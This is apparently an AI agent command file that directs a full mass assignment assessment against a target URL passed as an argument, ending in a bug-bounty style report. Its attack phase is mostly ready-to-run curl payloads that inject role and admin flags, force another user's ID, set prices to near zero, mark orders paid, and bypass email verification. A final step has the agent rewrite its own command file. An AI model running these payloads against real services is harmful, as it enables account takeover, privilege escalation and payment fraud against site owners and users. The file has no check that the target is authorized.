# Mass Assignment — Mass Assignment / Parameter Pollution

Target: $ARGUMENTS

Execute a full mass assignment assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "mass-assignment"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find endpoints that accept object/model data:
- Registration: POST /api/register
- Profile update: PUT /api/user/profile, PATCH /api/users/{id}
- Account creation by admin
- Checkout / order creation
- Any endpoint that takes a JSON body with multiple fields

---

## Phase 3 — Attack

### Attack 1 — Privilege Escalation via Registration
Add admin/role fields to registration request:
```bash
curl -s -X POST https://target.com/api/register \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"Pass123!","email":"attacker@evil.com","role":"admin","is_admin":true,"admin":1,"isAdmin":true,"userType":"admin","permissions":["admin","superuser"]}'

# Then login and check if admin role was assigned:
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"Pass123!"}'
```

### Attack 2 — Profile Update to Elevate Role
```bash
curl -s -X PUT https://target.com/api/user/profile \
  -H "Authorization: Bearer USER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"Attacker","role":"admin","is_admin":true,"balance":99999,"credits":99999}'

# Verify role after update:
curl -s https://target.com/api/user/me \
  -H "Authorization: Bearer USER_TOKEN"
```

### Attack 3 — Force User ID / Account Takeover
```bash
curl -s -X PUT https://target.com/api/user/profile \
  -H "Authorization: Bearer USER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@example.com","id":2,"userId":2}'
```

### Attack 4 — Price / Amount Manipulation
```bash
curl -s -X POST https://target.com/api/orders \
  -H "Authorization: Bearer USER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":"pro_plan","price":0.01,"amount":1,"discount":99}'
```

### Attack 5 — Status / State Manipulation
```bash
curl -s -X POST https://target.com/api/orders \
  -H "Authorization: Bearer USER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":"item123","status":"paid","payment_status":"completed"}'
```

### Attack 6 — Email Verification Bypass
```bash
curl -s -X POST https://target.com/api/register \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker@evil.com","password":"pass","verified":true,"email_verified":true,"emailVerified":true}'
```

### Attack 7 — Discover Hidden Fields
Fetch the response from GET /api/user/me and look for fields returned that weren't in your registration request — those are server-side fields that may accept mass assignment:
```bash
curl -s https://target.com/api/user/me \
  -H "Authorization: Bearer TOKEN"
# If response includes: {"id":1,"role":"user","is_admin":false,"verified":true}
# Then try submitting role, is_admin, verified in update request
```

---

## Phase 4 — Confirm

Confirmed if:
- Role/admin flag changed to elevated value after update
- Balance/credits modified arbitrarily
- Verification status bypassed
- Another user's data overwritten

Verify by fetching the resource after the update.

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Mass Assignment on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Mass Assignment — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which endpoint, which field was set unexpectedly, what privilege was gained}

## Vulnerable Endpoint
{URL}

## Proof of Concept

### Registration / Update Request with Extra Fields
```bash
{exact curl command}
```

### Verification Request (confirming field was accepted)
```bash
{curl command checking the result}
```

### Raw HTTP Requests
```
{full requests}
```

### Response Evidence
```
{response showing elevated role / modified balance / bypassed verification}
```

## Impact
{Concrete — "Regular user can set role=admin during registration and gain full admin access to the application"}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Use explicit allowlists (dtoallowed fields) for each endpoint. Never bind raw request bodies to ORM models. Validate and strip unexpected fields server-side.
```

---

## Phase 6 — Self-Update

Append new confirmed mass assignment fields/patterns to C:\Users\Harikrishna_Valugond\.claude\commands\mass-assignment.md.
